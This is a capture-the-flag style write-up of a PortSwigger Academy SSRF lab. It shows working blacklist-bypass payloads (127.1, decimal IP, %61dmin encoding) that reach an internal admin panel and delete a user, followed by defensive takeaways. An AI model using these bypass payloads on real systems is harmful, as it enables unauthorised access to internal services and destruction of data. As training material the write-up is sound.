# SSRF with blacklist-based input filter

**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Apprentice  
**Date Completed:** 5 December 2026  
**Status:** Solved

---

## Lab Description

This lab has a stock check feature protected by a blacklist-based anti-SSRF filter.  
The filter blocks common representations of localhost / loopback addresses.

The goal is to delete the user `carlos`.

---

## Tools Used

- Burp Suite Community Edition (Proxy + Repeater)

---

## Solution Steps

### 1. Identify the vulnerable parameter

```http
POST /product/stock HTTP/2
...
stockApi=...
```

### 2. Observe the blacklist

Direct attempts are blocked:

```
http://127.0.0.1/...   → "External stock check blocked for security reasons"
http://localhost/...   → blocked
```

### 3. Bypass the blacklist

Common bypasses that work against simple blacklists:

- Alternative IP representations: `127.1`, `127.0.1`, `2130706433` (decimal), etc.
- URL encoding of characters in the path (`%61` = `a`)

Successful payload used in this lab:

```http
stockApi=http://127.1/%61dmin
```

This reaches the admin panel.

### 4. Delete carlos

```http
stockApi=http://127.1/%61dmin/delete?username=carlos
```

(or the URL-encoded equivalent)

The lab is solved.

---

## Why the Payload Works

The blacklist only matches exact strings such as `127.0.0.1` and `localhost`.  
`127.1` is a valid alternative representation of the loopback address that many HTTP clients and the operating system still resolve to `127.0.0.1`.

Encoding part of the path (`%61dmin` → `admin`) can also help avoid simple string matching on the path.

---

## Screenshots

### Lab solved

![Lab solved](01-lab-solved.png)

### Deleting carlos

![Delete carlos](02-delete-carlos.png)

### Accessing admin with bypass

![Admin access](03-admin-access.png)

### 127.0.0.1 blocked by filter

![Blocked](04-127.0.0.1-blocked.png)

### Testing 127.1

![127.1 test](05-127.1-test.png)

---

## Key Takeaways

- Blacklist-based filters are almost always incomplete.
- Alternative representations of localhost (`127.1`, `127.0.1`, decimal/hex IP, IPv6, etc.) frequently bypass simple checks.
- URL encoding can help evade path-based filters.
- Prefer allow-lists over blacklists for SSRF protection.

---

## References

- [PortSwigger – Server-side request forgery (SSRF)](https://portswigger.net/web-security/ssrf)
- [Lab link](https://portswigger.net/web-security/ssrf/lab-ssrf-with-blacklist-filter)
